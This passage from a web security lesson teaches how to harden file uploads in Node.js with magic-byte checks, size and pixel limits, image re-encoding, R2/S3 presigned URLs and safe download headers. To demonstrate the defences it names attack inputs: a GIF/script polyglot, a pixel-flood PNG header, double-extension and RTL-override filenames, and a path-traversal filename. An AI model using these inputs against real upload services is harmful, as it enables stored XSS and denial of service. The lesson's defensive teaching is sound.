<p>Think of magic bytes as the DNA fingerprint stamped inside the first few bytes of the file. Even if someone renames <code>payload.html</code> to <code>cat.png</code>, its first bytes in hexadecimal are still <code>3C 21 44 4F</code> (ASCII <code>&lt;!DO</code>), never the official 8-byte PNG signature <code>89 50 4E 47 0D 0A 1A 0A</code>:</p>
<table>
  <thead>
    <tr>
      <th>Format</th>
      <th>MIME type</th>
      <th>Magic bytes (Hex)</th>
      <th>ASCII hint / Offset note</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>PNG</strong></td>
      <td><code>image/png</code></td>
      <td><code>89 50 4E 47 0D 0A 1A 0A</code></td>
      <td><code>.PNG....</code> (offset 0; immediately followed by <code>IHDR</code> chunk with width/height at bytes 16–23)</td>
    </tr>
    <tr>
      <td><strong>JPEG</strong></td>
      <td><code>image/jpeg</code></td>
      <td><code>FF D8 FF</code></td>
      <td>Start-of-Image marker <code>FF D8</code> + segment marker <code>FF</code> (e.g. <code>E0</code> JFIF or <code>E1</code> EXIF)</td>
    </tr>
    <tr>
      <td><strong>WebP</strong></td>
      <td><code>image/webp</code></td>
      <td><code>52 49 46 46 ?? ?? ?? ?? 57 45 42 50</code></td>
      <td><code>RIFF</code> at bytes 0–3 + 4-byte file length + <code>WEBP</code> at bytes 8–11</td>
    </tr>
    <tr>
      <td><strong>GIF</strong></td>
      <td><code>image/gif</code></td>
      <td><code>47 49 46 38 39 61</code> (or <code>37 61</code>)</td>
      <td><code>GIF89a</code> or <code>GIF87a</code> at offset 0</td>
    </tr>
    <tr>
      <td><strong>PDF</strong></td>
      <td><code>application/pdf</code></td>
      <td><code>25 50 44 46 2D</code></td>
      <td><code>%PDF-</code> at offset 0</td>
    </tr>
    <tr>
      <td><strong>ZIP / DOCX / XLSX / JAR</strong></td>
      <td><code>application/zip</code></td>
      <td><code>50 4B 03 04</code></td>
      <td><code>PK..</code> — note that Office files (<code>.docx</code>, <code>.xlsx</code>) and Java <code>.jar</code> are ZIP archives internally!</td>
    </tr>
  </tbody>
</table>

<p><strong>Visualizing the first 24 bytes of a PNG file:</strong> before reading Demo 2, look at how a PNG file packs its signature and image dimensions side-by-side into the very first 24 bytes (indexed <code>0</code> through <code>23</code>):</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bytes 0–7 (8 B)</span><span class="lz-t">PNG Signature</span><span class="lz-d"><code>89 50 4E 47 0D 0A 1A 0A</code> — fixed binary fingerprint proving the file starts like a PNG.</span></div>
  <div class="lz-step"><span class="lz-k">Bytes 8–11 (4 B)</span><span class="lz-t">Chunk length</span><span class="lz-d"><code>00 00 00 0D</code> (= 13 bytes) — byte length of the <code>IHDR</code> header block right after it.</span></div>
  <div class="lz-step"><span class="lz-k">Bytes 12–15 (4 B)</span><span class="lz-t">Chunk type "IHDR"</span><span class="lz-d"><code>49 48 44 52</code> — ASCII letters <code>"IHDR"</code> (Image Header), checked via <code>buf.subarray(12, 16)</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bytes 16–19 (4 B)</span><span class="lz-t">Width (4 bytes)</span><span class="lz-d">32-bit width in pixels (e.g. <code>00 00 02 00</code> = <code>512</code>), read via <code>buf.readUInt32BE(16)</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bytes 20–23 (4 B)</span><span class="lz-t">Height (4 bytes)</span><span class="lz-d">32-bit height in pixels (e.g. <code>00 00 02 00</code> = <code>512</code>), read via <code>buf.readUInt32BE(20)</code>.</span></div>
</div>
<p><strong>Reading those boxes in Node.js (quick syntax guide):</strong> binary data lives in a <code>Buffer</code> — think of it as an array of byte slots, each holding a number from <code>0</code> to <code>255</code> (written in 2-digit hexadecimal like <code>0x89</code> so every byte aligns neatly). In Demo 2 below, <code>buf.subarray(12, 16)</code> grabs a zero-copy slice of the 3rd box (bytes <code>12–15</code>) and converts it to <code>'IHDR'</code>. Then <code>buf.readUInt32BE(16)</code> and <code>buf.readUInt32BE(20)</code> read the 4th and 5th boxes (bytes <code>16–19</code> and <code>20–23</code>) as 32-bit unsigned integers in <strong>Big-Endian</strong> order (most significant byte first, just like reading numbers left-to-right: <code>00 00 02 00</code> = <code>0x0200</code> = <code>512</code> pixels).</p>

<p>Now run Demo 2 (<code>chay/sec-6-2-upload/02-magic-bytes-va-polyglot.mjs</code>) to inspect five real binary buffers — including a fake PNG, a <strong>GIF/HTML polyglot</strong>, and a 33-byte <strong>PNG Pixel Flood</strong>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-6-2-upload/02-magic-bytes-va-polyglot.mjs (core inspection function)</span>
function inspectMagicBytes(buf) {
  if (buf.length &gt;= 24 &amp;&amp;
      buf[0] === 0x89 &amp;&amp; buf[1] === 0x50 &amp;&amp; buf[2] === 0x4e &amp;&amp; buf[3] === 0x47 &amp;&amp;
      buf[4] === 0x0d &amp;&amp; buf[5] === 0x0a &amp;&amp; buf[6] === 0x1a &amp;&amp; buf[7] === 0x0a &amp;&amp;
      buf.subarray(12, 16).toString('ascii') === 'IHDR') {
    const width = buf.readUInt32BE(16);
    const height = buf.readUInt32BE(20);
    return { kind: 'PNG', mime: 'image/png', width, height };
  }
  if (buf.length &gt;= 3 &amp;&amp; buf[0] === 0xff &amp;&amp; buf[1] === 0xd8 &amp;&amp; buf[2] === 0xff) {
    return { kind: 'JPEG', mime: 'image/jpeg' };
  }
  if (buf.length &gt;= 12 &amp;&amp;
      buf.subarray(0, 4).toString('ascii') === 'RIFF' &amp;&amp;
      buf.subarray(8, 12).toString('ascii') === 'WEBP') {
    return { kind: 'WEBP', mime: 'image/webp' };
  }
  if (buf.length &gt;= 5 &amp;&amp; buf.subarray(0, 5).toString('ascii') === '%PDF-') {
    return { kind: 'PDF', mime: 'application/pdf' };
  }
  if (buf.length &gt;= 6 &amp;&amp; (buf.subarray(0, 6).toString('ascii') === 'GIF89a' || buf.subarray(0, 6).toString('ascii') === 'GIF87a')) {
    return { kind: 'GIF', mime: 'image/gif' };
  }
  return { kind: 'UNKNOWN', mime: 'application/octet-stream' };
}</code></pre>
<p>Real output from running <code>node chay/sec-6-2-upload/02-magic-bytes-va-polyglot.mjs</code>:</p>
<div class="out">=== DEMO 2: KIEM TRA MAGIC BYTES, POLYGLOT VA PIXEL FLOOD ===

Tep: avatar-that.png (client khai: image/png, kich thuoc: 33 B)
  12 byte dau (hex): 89 50 4e 47 0d 0a 1a 0a 00 00 00 0d
  Nhan dien that   : PNG (image/png)
  Quyet dinh       : HOP LE — anh 512x512 (~1.0 MB RAM khi giai nen).

Tep: bao-cao.pdf (client khai: application/pdf, kich thuoc: 29 B)
  12 byte dau (hex): 25 50 44 46 2d 31 2e 37 0a 31 20 30
  Nhan dien that   : PDF (application/pdf)
  Quyet dinh       : HOP LE — khop magic bytes; khi tra ve phai kem nosniff + Content-Disposition: attachment.

Tep: gia-mao.png (client khai: image/png, kich thuoc: 40 B)
  12 byte dau (hex): 3c 21 44 4f 43 54 59 50 45 20 68 74
  Nhan dien that   : UNKNOWN (application/octet-stream)
  Quyet dinh       : CHAN — chu ky nhi phan KHONG khop bat ky dinh dang cho phep nao!

Tep: polyglot.gif (client khai: image/gif, kich thuoc: 39 B)
  12 byte dau (hex): 47 49 46 38 39 61 2f 2a 3c 73 63 72
  Nhan dien that   : GIF (image/gif)
  Canh bao Polyglot: 6 byte dau dung la GIF89a, nhung phan than lai giau chuoi &lt;script&gt;!
  Bai hoc          : Chi kiem magic bytes CHUA DU — phai tai ma hoa anh (re-encode) + nosniff + ten mien rieng!

Tep: pixel-bomb.png (client khai: image/png, kich thuoc: 33 B)
  12 byte dau (hex): 89 50 4e 47 0d 0a 1a 0a 00 00 00 0d
  Nhan dien that   : PNG (image/png)
  Quyet dinh       : CHAN PIXEL FLOOD — anh 50000x50000 = 2,500,000,000 px (~9536.7 MB RAM khi giai nen)!</div>

<p>Pause and appreciate two massive insights from that output:</p>
<ol>
  <li><strong>Polyglot files beat magic-byte-only checks!</strong> Look at <code>polyglot.gif</code>: its first 6 bytes genuinely spell <code>GIF89a</code> (<code>47 49 46 38 39 61</code>), yet right after those 6 bytes sits valid HTML/JS! Similarly, attackers hide PHP or JavaScript inside JPEG EXIF comments. If you serve the original uploaded bytes straight back without <code>nosniff</code> or on a misconfigured server, the hidden payload can still execute.</li>
  <li><strong>Image re-encoding (transcoding) is the ultimate sanitizer for images.</strong> For avatars and photos, after validating magic bytes and pixel dimensions, run the image through a battle-tested decoder/encoder like <strong>Sharp</strong> (libvips) in Node.js (see <a href="/courses/media-processing">Media Processing (Sharp + FFmpeg)</a>): decode the raw pixels and write a brand-new WebP/JPEG/PNG buffer. That single step simultaneously (a) destroys any polyglot script hidden in trailing bytes or EXIF comments, (b) strips privacy-leaking GPS/camera EXIF metadata (so students don't accidentally publish their home GPS coordinates in a profile photo!), and (c) guarantees the output is a structurally valid image.</li>
</ol>

<p><strong>Also watch out for sneaky filename tricks:</strong></p>
<ul>
  <li><strong>Double extensions:</strong> <code>shell.php.jpg</code> or <code>report.pdf.html</code> — legacy Apache configs or naive regexes checking <code>/.jpg/</code> anywhere in the string get fooled into accepting or executing them.</li>
  <li><strong>Unicode Right-to-Left Override (<code>U+202E</code>):</strong> a filename containing an invisible RTL control character makes <code>invoice_&#92;u202Egpj.exe</code> display visually in a UI as <code>invoice_exe.jpg</code>, tricking support staff into running an executable!</li>
  <li><strong>The permanent cure for ALL filename attacks:</strong> never use the user's filename on disk or in your R2/S3 object key! Generate a random <strong>UUID</strong> on the server (e.g., <code>uploads/{userId}/{uuid}.{safeExt}</code>), keep the cleaned original filename strictly as a display string in PostgreSQL, and sanitize it before putting it into <code>Content-Disposition</code>.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Trap — believing <code>file-type</code> / magic-byte inspection alone makes an upload 100% safe.</strong> Magic bytes only prove what the <em>first few bytes</em> look like. They do NOT stop a <code>GIF89a&lt;script&gt;...</code> polyglot, do NOT stop a valid PDF containing embedded JavaScript or phishing links, do NOT stop a 33-byte PNG claiming 50,000&times;50,000 pixels, and do NOT stop a valid <code>.docx</code> containing malicious macros. Magic bytes are Layer 1 — you still need pixel/size limits, image re-encoding, isolated R2/S3 storage, and safe download headers.</p></div>

<h3>4. File size &amp; decompression bombs: stopping RAM and disk exhaustion across every layer</h3>
<p>In Demo 1, we simulated what happens when a handler trusts a <strong>client-declared size</strong> (512 bytes) while 2.5 MB of chunks actually arrive. How does that attack work on <em>real</em> HTTP traffic? Importantly, over a real HTTP connection, Nginx and Node's HTTP parser strictly cut the request body at the exact <code>Content-Length</code> byte count (extra bytes are rejected or parsed as the next request — so literally sending 2.5 MB after <code>Content-Length: 512</code> does not happen on a real HTTP parser). Instead, real-world attackers bypass naive size checks in two ways: (1) sending <code>Transfer-Encoding: chunked</code> with <em>no</em> <code>Content-Length</code> header at all, so an <code>if (req.headers['content-length'] &gt; MAX)</code> check sees <code>undefined</code> and skips right past it; or (2) falsifying a <strong>client-declared size</strong> that your application trusts (such as a <code>fileSize</code> form field, a custom header like <code>X-File-Size</code>, or an individual part's declared size inside a multipart payload). If your Node.js handler collects every chunk into an array until the <code>end</code> event before checking <code>buffer.length</code>, an attacker can pump gigabytes into RAM and crash your process with <code>FATAL ERROR: JavaScript heap out of memory</code> before your size check ever runs.</p>
<p>The rule is ironclad: <strong>count actual bytes as each chunk arrives, and destroy/abort the stream the exact millisecond <code>receivedBytes &gt; maxBytes</code></strong>.</p>
<p>Even trickier are <strong>decompression bombs</strong> (also covered alongside broader payload DoS in <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Lesson 6.4</a>):</p>
<ul>
  <li><strong>Image Pixel Flood:</strong> Look back at Demo 2's <code>pixel-bomb.png</code>. The file itself is tiny (just 33 bytes in our header demo, or a few kilobytes of solid-color compressed data in a real PNG!), so it sails right past a 2 MB file-size limit. Yet its <code>IHDR</code> header declares <code>50,000 &times; 50,000</code> pixels. When a naive image library tries to allocate an uncompressed 4-byte RGBA canvas in RAM, it requests <code>2,500,000,000 &times; 4 bytes</code> &approx; <strong>9.5 GB of RAM</strong> — instant OOM crash! Defense: check pixel dimensions BEFORE decoding (in Sharp, set <code>sharp(buf, { limitInputPixels: 25_000_000 })</code>; Sharp has a built-in default cap too, and lowering it explicitly for avatars keeps memory tight).</li>
  <li><strong>Zip Bomb (Archive Decompression Bomb):</strong> Because ZIP compresses repeated zero bytes aggressively, a tiny compressed archive can expand into gigabytes upon extraction — and remember that <code>.docx</code>, <code>.xlsx</code>, <code>.pptx</code>, and <code>.epub</code> are ZIP files under the hood! Whenever your backend unzips any user file, enforce BOTH a maximum entry count and a running cap on <em>total decompressed bytes</em>, aborting immediately if exceeded.</li>
</ul>

<p>In production, never rely on a single size check — enforce limits across five stacked layers:</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Reverse Proxy</span><span class="lz-v"><strong>Nginx</strong> <code>client_max_body_size 5m;</code> (per-route location block) drops giant HTTP bodies before Node.js or Spring Boot even wakes up.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · App Stream</span><span class="lz-v"><strong>Multer</strong> <code>limits: { fileSize, files, fields }</code> or <strong>Spring</strong> <code>spring.servlet.multipart.max-file-size</code> aborts mid-stream without buffering gigabytes in RAM.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · Media Decoder</span><span class="lz-v"><strong>Sharp</strong> <code>limitInputPixels</code> + timeout/worker memory limits reject 50,000&times;50,000 pixel floods before allocating an uncompressed canvas.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · Object Storage</span><span class="lz-v"><strong>AWS S3</strong> supports a Presigned POST <code>content-length-range</code> policy to reject oversized uploads up front. <strong>Cloudflare R2</strong> does <em>not</em> support Presigned POST policies — with R2 (and Presigned PUT in general), you can lock the signed <code>Content-Type</code>, while size limits MUST be verified via <code>HeadObject</code> on <code>/complete</code> followed by immediate <code>DeleteObject</code> if oversized.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 5 · Account Quota</span><span class="lz-v">Per-user rate limiting (<a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Lesson 4.4</a>) + total storage quota per user/org + scheduled cleanup of incomplete uploads to prevent storage-bill DoS.</span></div>
</div>

<h3>5. Storing on Cloudflare R2 / AWS S3 and never executing uploaded files</h3>
<p>Suppose you validated the bytes and limited the size. <strong>Where should the file actually live?</strong> On a student's first VPS deployment, the temptation is to save uploads into <code>./public/uploads/</code> inside the Node.js or Docker container. Here is why production teams move user uploads to <strong>Object Storage (Cloudflare R2 or AWS S3)</strong> as early as possible (for deep storage setup, see <a href="/courses/object-storage">Object Storage (Cloudflare R2)</a>):</p>
<ul>
  <li><strong>Zero execution surface:</strong> R2 and S3 are pure object stores — they have no PHP-FPM, no JSP/Tomcat engine, no Node <code>require()</code>, and no OS shell. Even if a <code>.php</code> or <code>.sh</code> file lands in an R2 bucket, R2 can <em>never</em> execute it on a server.</li>
  <li><strong>Isolated disk &amp; stateless containers:</strong> Docker containers restart and redeploy cleanly without losing user uploads, and a burst of uploads can never fill up your VPS root partition and crash PostgreSQL or Redis.</li>
  <li><strong>Separate cookieless origin (sandbox domain):</strong> Serve public user uploads from a dedicated bucket and hostname with <em>no</em> session cookies — for example, host user files on <code>https://cdn-user-content.example.com</code> completely separated from your main app at <code>https://app.example.com</code> (and never set wildcard parent-domain cookies like <code>Domain=.example.com</code>; for maximum isolation, teams even use a distinct registrable domain like GitHub's <code>githubusercontent.com</code>). Because they are different origins under the browser's <strong>Same-Origin Policy (SOP)</strong>, even if a worst-case bug ever allowed XSS inside an uploaded file on <code>cdn-user-content.example.com</code>, that script cannot read cookies, <code>localStorage</code>, or authenticated API responses from <code>app.example.com</code>. Meanwhile, keep private files (invoices, IDs, student submissions) in a <strong>private bucket</strong> served only via short-lived <strong>Presigned GET URLs</strong> after verifying record ownership (<a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Lesson 3.1</a>).</li>
</ul>

<p>Choose between two upload patterns depending on file size:</p>
<table>
  <thead>
    <tr>
      <th>Upload pattern</th>
      <th>Best for</th>
      <th>How data flows</th>
      <th>Key security requirements</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Server-proxied upload</strong></td>
      <td>Small files (avatars, thumbnails &le; 2–5 MB)</td>
      <td>Browser &rarr; Backend (stream limit + magic bytes + Sharp re-encode) &rarr; R2/S3 (UUID key)</td>
      <td>Backend inspects every byte before it ever touches R2; safest for images because Sharp produces a brand-new clean file.</td>
    </tr>
    <tr>
      <td><strong>Presigned URL upload</strong></td>
      <td>Large files (videos, slides, attachments 10 MB–several GB)</td>
      <td>Browser asks Backend for a short-lived signed PUT URL (R2/S3) or Presigned POST policy (AWS S3 only) &rarr; Browser uploads straight to R2/S3 &rarr; Browser calls <code>POST /complete</code></td>
      <td>Backend MUST use a short TTL, lock the signed <code>Content-Type</code> via <code>safePresignContentType()</code>, generate the single key server-side (<code>uploads/{userId}/{uuid}</code>), and — because Cloudflare R2 does not support Presigned POST <code>content-length-range</code> — verify ownership + <code>HeadObject</code> size on <code>/complete</code> and call <code>DeleteObject</code> immediately if oversized.</td>
    </tr>
  </tbody>
</table>

<p><strong>Three core guardrails when issuing a Presigned URL (interview favorites):</strong></p>
<ul>
  <li><strong>Short TTL (5–15 minutes):</strong> Sign every upload URL with a brief expiration (<code>expiresIn: 300</code> to <code>900</code> seconds — just long enough for the client to start uploading). If a signed URL leaks into browser history, logs, or a chat message, it expires quickly instead of granting long-term write access.</li>
  <li><strong>Lock signed headers (filtered by <code>safePresignContentType</code>):</strong> Any <code>Content-Type</code> (and exact <code>Content-Length</code>, if signed) included in the signature MUST match the client's actual HTTP request — R2/S3 rejects mismatches with HTTP <code>403</code>. Always pass the client's requested MIME and filename through <code>safePresignContentType()</code> before signing so active content is locked to <code>application/octet-stream</code>; and remember that AWS S3's <code>content-length-range</code> POST policy does not exist on R2, so R2/PUT flows still require <code>HeadObject</code> + immediate <code>DeleteObject</code> on <code>/complete</code>.</li>
  <li><strong>Sign exactly ONE server-generated key:</strong> Your presign endpoint must mint a fresh key such as <code>uploads/{userId}/{uuid}.{safeExt}</code> itself and bind the signature strictly to that one key — never accept a target <code>key</code> from the client when issuing a ticket, or an attacker could request write access to overwrite another user's or system file.</li>
</ul>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-2-upload-a2.webp" alt="Production-grade Presigned URL upload architecture: backend issues a signed time-limited upload ticket, client uploads directly to isolated R2/S3 object storage under size limits, backend verifies ownership and downgrades active types, and files are served from a separate sandboxed island domain."></p>
<p><em>Above:</em> end-to-end production flow for direct-to-R2/S3 uploads. Notice how the backend stays in full control of security decisions (ticket signing, ownership check, active-content downgrade) without having to proxy gigabytes of video traffic through Node.js RAM.</p>

<p><strong>The golden rule — NEVER execute uploaded files (on the server OR in the browser!):</strong></p>
<ol>
  <li><strong>Server-side:</strong> Never store uploads inside webroot or source directories. Never pass user-uploaded paths to <code>require()</code>, <code>import()</code>, <code>eval()</code>, or a shell command. If your app ever uses a temporary local folder (e.g., for FFmpeg video processing), store files with UUID names, strip execute permissions (<code>0600</code> / <code>noexec</code> mount), and delete them in a <code>finally</code> block. If Nginx ever serves a static upload folder on a legacy server, explicitly disable script execution in that location block.</li>
  <li><strong>Browser-side (stopping Stored XSS &amp; MIME sniffing):</strong> Remember what you learned in <a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Lesson 5.4</a> and <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a> — even if the server refuses to run <code>.html</code> or <code>.svg</code>, the <strong>victim's browser will happily run it</strong> unless you serve user files from a separate cookieless origin (such as <code>https://cdn-user-content.example.com</code> isolated from <code>https://app.example.com</code>) AND lock down four HTTP response headers together:
    <ul>
      <li><strong>Always return a server-decided, allowlisted <code>Content-Type</code> (and downgrade active content):</strong> determine the response <code>Content-Type</code> from your server's verified allowlist (never echo an untrusted client header); force active or unlisted formats — HTML, SVG, JS, XML, SWF (checked by <em>both</em> MIME type AND extension) — down to <code>Content-Type: application/octet-stream</code>.</li>
      <li><strong><code>X-Content-Type-Options: nosniff</code>:</strong> stops browsers from guessing HTML/JS out of bytes (defense-in-depth fallback layer).</li>
      <li><strong><code>Content-Disposition: attachment; filename="safe-name.pdf"</code>:</strong> instructs the browser to download the file to disk rather than render it inline inside a tab (sanitize CRLF <code>&#92;r&#92;n</code>, quotes, and slashes out of <code>filename</code> so attackers cannot inject headers!).</li>
      <li><strong><code>Content-Security-Policy: default-src 'none'; sandbox</code>:</strong> even if something forces inline display, the browser runs it inside an isolated opaque sandbox with zero scripts and zero cookies.</li>
    </ul>
  </li>
</ol>

<div class="note-ct"><strong>Real lesson from a live student production project (14/11/2026):</strong> While authoring the Object Storage course and reproducing upload flows on a local MinIO lab (no exploitation observed in production), a real student backend using Cloudflare R2 uncovered <strong>three subtle Presigned URL bugs at once</strong>: (1) Two presign endpoints (<code>POST /files/presign</code> for a file hub and <code>presignAttachment</code> for work issue attachments) signed the raw <code>ContentType</code> claimed by the client without passing through <code>assertSafeUploadType</code> — letting users upload active content (HTML, SVG, JS) with its executable MIME type into the shared media bucket! (2) The video completion endpoint <code>/files/upload/presign-r2/complete</code> only checked a regex <code>^video/...</code> on the key without verifying ownership, so a caller could register another user's video key under their own pending queue — and the expiration cleanup cron deleted objects by key without verifying the owner. (3) Oversized uploads were rejected on <code>/complete</code>, yet the object itself remained in the R2 bucket permanently. <strong>How it was fixed:</strong> a centralized <code>safePresignContentType()</code> helper downgraded HTML/SVG/JS/XML (by MIME type <em>or</em> extension) to <code>application/octet-stream</code> before signing (preserving downloadability without executing in browsers), <code>/complete</code> enforced <code>keyBelongsToUser</code> (returning <code>403 KEY_NOT_OWNED</code>) and deleted oversized objects immediately, and the cleanup cron skipped any queue entry whose key did not belong to its creator. <strong>Takeaway:</strong> every upload entry point — Multer, Presigned URL, and Import-from-URL — MUST go through ONE shared security gate, and every endpoint accepting a storage <code>key</code> from the client MUST verify ownership!</div>

<p>Now let us run Demo 3 (<code>chay/sec-6-2-upload/03-pipeline-upload-chuan-production.mjs</code>), which implements that entire production defense pipeline in pure Node.js (zero npm installs) and puts it through 8 live scenarios (2 PASS + 6 BLOCK):</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-6-2-upload/03-pipeline-upload-chuan-production.mjs (core production helpers)</span>
export function safePresignContentType(claimedContentType, originalFilename = '') {
  const normalizedMime = String(claimedContentType || '').split(';')[0].trim().toLowerCase();
  const ext = path.posix.extname(String(originalFilename || '').trim().toLowerCase());
  if (!normalizedMime || ACTIVE_CONTENT_MIMES.has(normalizedMime) || ACTIVE_CONTENT_EXTS.has(ext)) {
    return 'application/octet-stream';
  }
  return normalizedMime;
}

export function readStreamWithByteLimit(chunks, maxBytes) {
  const accepted = [];
  let total = 0;
  for (const chunk of chunks) {
    total += chunk.length;
    if (total &gt; maxBytes) {
      return { ok: false, reason: 'PAYLOAD_TOO_LARGE', bytesReadBeforeAbort: total, maxBytes };
    }
    accepted.push(chunk);
  }
  return { ok: true, buffer: Buffer.concat(accepted), size: total };
}

export function buildSafeStorageKey(userId, ext) {
  if (!/^[a-zA-Z0-9_-]{1,64}$/.test(String(userId))) throw new Error('INVALID_USER_ID');
  if (!/^[a-z0-9]{1,8}$/.test(String(ext))) throw new Error('INVALID_EXT');
  return &#96;uploads/&#36;{userId}/&#36;{crypto.randomUUID()}.&#36;{ext}&#96;;
}

export function keyBelongsToUser(storageKey, userId) {
  const expectedPrefix = &#96;uploads/&#36;{userId}/&#96;;
  if (typeof storageKey !== 'string' || !storageKey.startsWith(expectedPrefix)) return false;
  const rest = storageKey.slice(expectedPrefix.length);
  return /^[a-zA-Z0-9._-]+$/.test(rest) &amp;&amp; !rest.includes('..');
}

export function buildSafeDownloadHeaders(contentType, displayName) {
  const safeName = sanitizeDownloadFilename(displayName);
  const safeType = safePresignContentType(contentType, safeName);
  return {
    'Content-Type': safeType,
    'X-Content-Type-Options': 'nosniff',
    'Content-Disposition': &#96;attachment; filename="&#36;{safeName}"&#96;,
    'Content-Security-Policy': "default-src 'none'; sandbox",
  };
}</code></pre>
<p>Real output from running <code>node chay/sec-6-2-upload/03-pipeline-upload-chuan-production.mjs</code>:</p>
<div class="out">=== DEMO 3: PIPELINE UPLOAD CHUAN PRODUCTION (2 PASS + 6 BLOCK) ===

[PASS 1] Avatar PNG hop le (ten file doc bi doi thanh UUID):
  status=201 | key=uploads/sv_cuong/80301c98-50e2-42de-adc6-f91d8cc4aad9.png
  headers={"Content-Type":"image/png","X-Content-Type-Options":"nosniff","Content-Disposition":"attachment; filename=&#92;"my-avatar.png&#92;"","Content-Security-Policy":"default-src 'none'; sandbox"}

[PASS 2 — HA CAP AN TOAN] Presigned URL voi diagram.svg (image/svg+xml):
  signedContentType=application/octet-stream | key=uploads/sv_cuong/c068ed7e-7610-41ad-a9e0-9ae98a85a559.bin
  downloadHeaders={"Content-Type":"application/octet-stream","X-Content-Type-Options":"nosniff","Content-Disposition":"attachment; filename=&#92;"diagram.svg&#92;"","Content-Security-Policy":"default-src 'none'; sandbox"}

[BLOCK 1] HTML doi lot PNG: {"status":415,"code":"UNKNOWN_FILE_SIGNATURE"}
[BLOCK 2] PNG Pixel Flood 50000x50000: {"status":415,"code":"IMAGE_PIXEL_LIMIT_EXCEEDED"}
[BLOCK 3] Stream vuot 2 MB: {"status":413,"code":"PAYLOAD_TOO_LARGE","detail":"Vuot han muc 2097152 B"}
[BLOCK 4] SVG vao luong Avatar: {"status":415,"code":"UNKNOWN_FILE_SIGNATURE"}
[BLOCK 5] IDOR tren /complete (key cua nguoi khac): {"status":403,"code":"KEY_NOT_OWNED"}
[BLOCK 6] Object qua 10 MB tren R2: {"status":413,"code":"OBJECT_TOO_LARGE_DELETED","deletedFromBucket":true} | con trong bucket? false</div>

<p>Read every line of that output — that is defense in depth working in harmony! Even when <code>[PASS 1]</code> receives the hostile filename <code>../../evil/my-avatar.png</code>, the key on R2 is a pure UUID (<code>uploads/sv_cuong/80301c98-50e2-42de-adc6-f91d8cc4aad9.png</code>) and the download header only exposes the safe basename <code>my-avatar.png</code>. In <code>[PASS 2]</code>, a teammate uploading <code>diagram.svg</code> to a work-issue attachment endpoint is not broken — it still uploads and downloads cleanly — yet its signed <code>Content-Type</code> is downgraded to <code>application/octet-stream</code> with <code>.bin</code> key extension so no browser will ever execute it as XSS. And in <code>[BLOCK 5]</code> &amp; <code>[BLOCK 6]</code>, key hijacking returns <code>403 KEY_NOT_OWNED</code> while oversized R2 objects are deleted immediately (<code>con trong bucket? false</code>).</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — hardening your main Multer upload route while leaving a "side door" unguarded.</strong> Teams often write clean magic-byte + Sharp validation for <code>POST /api/avatar</code>, write a comment saying <em>"// active files rejected on every upload path"</em>, and then six months later another feature adds a Presigned URL endpoint or an "Import from URL" feature that skips the shared gate. Comments do not enforce security — grep your codebase for every <code>multer</code>, <code>getSignedUrl</code>, <code>PutObjectCommand</code>, and <code>fetch</code> call, and route ALL of them through one central <code>uploadPolicy</code> module.</p></div>

<h3>6. Production wiring in Express (Multer + Sharp + R2) — and Over in Spring Boot (Java)</h3>
<p>How do you wire Demo 3's exact logic into a real Express + TypeScript backend running behind Nginx with Cloudflare R2? Below is the production pattern <em>(illustrative snippet — not executed inside this lesson; mirrors Demo 3 above)</em>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Express + Multer + Sharp + Cloudflare R2 (illustrative — not executed here; same behavior as Demo 3)</span>
import express from 'express';
import multer from 'multer';
import sharp from 'sharp';
import crypto from 'node:crypto';
import { S3Client, PutObjectCommand } from '@aws-sdk/client-s3';
import { detectRealFileType } from './uploadPolicy.js';

const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 2 * 1024 * 1024, files: 1 }, <span class="tok-comment">// abort stream above 2 MB</span>
});

const r2 = new S3Client({
  region: 'auto',
  endpoint: process.env.R2_ENDPOINT,
  credentials: { accessKeyId: process.env.R2_ACCESS_KEY_ID, secretAccessKey: process.env.R2_SECRET_ACCESS_KEY },
});

app.post('/api/profile/avatar', requireAuth, upload.single('avatar'), async (req, res) =&gt; {
  if (!req.file) return res.status(400).json({ error: 'FILE_REQUIRED' });

  <span class="tok-comment">// 1. Verify real magic bytes + pixel dimensions</span>
  const detected = detectRealFileType(req.file.buffer);
  if (!detected.ok || !['image/png', 'image/jpeg', 'image/webp'].includes(detected.mime)) {
    return res.status(415).json({ error: 'INVALID_IMAGE_TYPE' });
  }

  <span class="tok-comment">// 2. Re-encode with Sharp: destroys polyglots &amp; strips EXIF GPS metadata</span>
  const cleanWebp = await sharp(req.file.buffer, { limitInputPixels: 25_000_000 })
    .rotate()
    .resize(512, 512, { fit: 'cover' })
    .webp({ quality: 82 })
    .toBuffer();

  <span class="tok-comment">// 3. Store in R2 with server-generated UUID key (never client filename!)</span>
  const key = &#96;avatars/&#36;{req.user.id}/&#36;{crypto.randomUUID()}.webp&#96;;
  await r2.send(new PutObjectCommand({
    Bucket: process.env.R2_BUCKET,
    Key: key,
    Body: cleanWebp,
    ContentType: 'image/webp',
    CacheControl: 'public, max-age=31536000, immutable',
  }));

  <span class="tok-comment">// 4. Persist key + ownerId in PostgreSQL via Prisma (omitted for brevity)</span>
  return res.status(201).json({ key });
});</code></pre>
<p>And at your Nginx reverse proxy layer in front of Express (for deep Nginx config, see <a href="/courses/nginx">Nginx</a>): set <code>client_max_body_size 3m;</code> on the avatar route so Nginx drops 500 MB spam payloads before they ever reach Node.js.</p>

